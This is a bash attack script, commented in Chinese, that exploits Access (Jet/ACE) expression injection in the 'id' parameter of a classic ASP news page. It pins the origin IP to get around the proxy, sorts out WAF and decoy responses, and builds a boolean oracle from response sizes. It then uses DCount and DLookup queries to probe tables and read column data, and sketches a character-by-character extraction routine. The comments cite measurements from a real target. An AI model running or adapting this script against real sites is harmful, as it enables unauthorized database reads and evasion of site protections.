#!/usr/bin/env bash
# 经典 ASP /News_xx.asp?id —— Jet/ACE(Access) 表达式注入
#   ① 定性（*1 / *0 / \ / Mod） ② 稳定布尔 oracle ③ DCount/DLookup 库内读取
# 用法:
#   bash news_xx_jet_oracle.sh <HOST> <ORIGIN_IP> [BASE_ID] [条件表达式]
#   bash news_xx_jet_oracle.sh www.example.com 203.0.113.10 171
#   bash news_xx_jet_oracle.sh www.example.com 203.0.113.10 171 'Left(DLookup("Title","news"),1)<"m"'
# 只读；间隔 SLEEP 秒。必须钉 IP 直连（漏 --noproxy 会拿到代理页 = 假阳性）。
set -u
HOST="${1:?usage: $0 <HOST> <ORIGIN_IP> [BASE_ID] [cond]}"
ORIGIN="${2:?origin ip}"
ID="${3:-171}"
COND="${4:-}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64)}"
SLEEP="${SLEEP:-3}"

get() { # get <id 表达式> -> "code|bytes|redirect"
  curl -sk --noproxy '*' --http1.1 --resolve "$HOST:443:$ORIGIN" -A "$UA" \
       -o /tmp/bx_last.html -w '%{http_code}|%{size_download}|%{redirect_url}' \
       -G --data-urlencode "id=$1" "https://$HOST/News_xx.asp"
  sleep "$SLEEP"
}

# 本目标实测四类回显，只看 status+字节数：
#   T 真/无行 : 200 + Content-Length: 0（本目标实测就是 0B，不是 302）
#   F 假/有行 : 200 且 >=18000B（真实文章 ~19.1KB）
#   E 异常    : 63B WAF『非法信息』页 / ~16210B『关于我们』诱饵页 / 其他
classify() {
  local code sz
  code="${1%%|*}"; sz="${1#*|}"; sz="${sz%%|*}"; sz="${sz:-0}"
  if [ "$code" = "302" ] || [ "$code" = "301" ] || [ "$code" = "303" ] || [ "$sz" -eq 0 ]; then echo T
  elif [ "$code" = "200" ] && [ "$sz" -ge 18000 ]; then echo F
  else echo E; fi
}

oracle() { # oracle "<条件>" -> T/F/E
  local r v
  r=$(get "$ID-$ID*CInt($1)"); v=$(classify "$r")
  printf '    %s  %s\n' "$v" "$r" >&2
  echo "$v"
}

echo "== 0. 基线 =="
printf '  id=%s -> %s\n' "$ID" "$(get "$ID")"

echo "== 1. 表达式求值定性（Jet/ACE 专属：\\ 整除、Mod 关键字）=="
for q in "$ID*1" "$ID*0" "$ID\\1" "$ID Mod $((ID+1))"; do
  printf '  %-18s -> %s\n' "$q" "$(get "$q")"
done

echo "== 2. 布尔 oracle： id=$ID-$ID*CInt(cond)  真=T/0B 假=F/19KB =="
o1=$(oracle "1<2"); o2=$(oracle "1>2")
printf '  1<2 => %s（期望 T）  1>2 => %s（期望 F）\n' "$o1" "$o2"
[ "$o1" = T ] && [ "$o2" = F ] || { echo "[!] oracle 未成立，见 usage 失败排查"; exit 1; }

echo "== 3. 表存在性 DCount(\"*\",\"<表>\")>0 =="
for t in news Link; do
  printf '  %-26s -> %s\n' "DCount(\"*\",\"$t\")>0" "$(oracle "DCount(\"*\",\"$t\")>0")"
done

echo "== 4. 已知列可读性 Left(DLookup(\"Title\",\"news\"),1) 与 \"m\" 比较 =="
printf '  < "m" -> %s（真=T）  > "m" -> %s（假=F）\n' \
  "$(oracle "Left(DLookup(\"Title\",\"news\"),1)<\"m\"")" \
  "$(oracle "Left(DLookup(\"Title\",\"news\"),1)>\"m\"")"

if [ -n "$COND" ]; then
  echo "== 5. 单发条件： $COND =="
  oracle "$COND"
fi

# ---- 逐字符读取（实验，未验证）----
# Len() 在本目标所有形态均返回 0B（与"真"同形），长度未知 ⇒ 下列逻辑需先解决 0B 歧义：
#   char_at <expr> <n> <已知前缀>   用 Left(expr,n) > "前缀+候选" 二分 31..127
# 字面量内的双引号要写成 ""；Jet Text Compare 下大小写不可分；中文等非 ASCII 不可靠。